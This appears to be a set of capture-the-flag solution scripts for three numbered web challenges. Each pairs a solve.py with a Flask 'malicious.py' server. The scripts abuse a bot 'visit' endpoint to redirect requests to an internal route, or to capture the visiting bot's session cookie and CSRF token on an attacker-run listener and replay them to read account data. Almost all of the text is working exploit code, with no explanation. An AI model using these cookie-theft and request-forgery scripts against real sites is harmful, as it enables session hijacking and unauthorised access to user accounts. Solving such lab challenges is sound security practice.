# 11 - 
# solve.py
import requests

name = "server_name"
aname = "attacker_name"
url = f"http://www.{name}.local"
aurl = f"http://www.{aname}.local"
csrf = requests.get(f"{url}/get-csrf-token").text.strip()
requests.get(f"{url}/visit?url={aurl}:1234/divert", headers={"X-CSRF-Token": csrf}).text.strip()
print(requests.get(f"{url}/info?account=1", headers={"X-CSRF-Token": csrf}).text.strip())

# malicious.py
from flask import Flask, redirect

app = Flask(__name__)

name = "server_name"
aname = "attacker_name"
url = f"http://www.{name}.local"
aurl = f"http://www.{aname}.local"

@app.route('/divert', methods=["GET"])
def root():
    return redirect (f"{url}/is-exposed")

if __name__ == '__main__':
    app.run(host=f'www.{aname}.local', port=1234, debug=True)

# 13 - 

# solve.py
import requests

name = "server_name"
url = f"http://www.{name}.local"

csrf_token = requests.get(f"{url}/get-csrf-token").text.strip()

requests.get(f"{url}/visit?url={url}:1234/log?csrf={csrf_token}", headers={"X-CSRF-Token": csrf_token})

# malicious.py
from flask import Flask, request
import requests

app = Flask(__name__)

name = "server_name"
url = f"http://www.{name}.local"

@app.route('/log', methods=["GET"])
def root():
    csrf_token = request.args.get("csrf")
    cookie = None
    for chunk in request.headers.get("Cookie", "").split(";"):
        cname, seperator, val = chunk.strip().partition("=")
        if cname == "session" and seperator == "=":
            cookie = val
            break
    if not cookie:
        return "Missing cookie\n", 400
    try:
        print(requests.get(f"{url}/info?account=1", cookies={"session": cookie}, headers={"X-CSRF-Token": csrf_token}).text.strip())
    except:
        print("Err")
    return "Bye"

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=1234, debug=True)

# 14
# malicious.py
from flask import Flask, request
import requests

app = Flask(__name__)

# the challenge host
name = "server_name"
url = f"http://www.{name}.local"

@app.route('/log', methods=["GET"])
def root():
    cookie = None
    for chunk in request.headers.get("Cookie", "").split(";"):
        cname, seperator, val = chunk.strip().partition("=")
        if cname == "session" and seperator == "=":
            cookie = val
            break
    if not cookie:
        return "Missing cookie\n", 400
    try:
        print(requests.get(f"{url}/info?account=1", cookies={"session": cookie}).text.strip())
    except:
        print("Err")
    return "Bye"

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=1234, debug=True)


# run curl http://www.name.local/visit?url=http://www.name.local:1234/log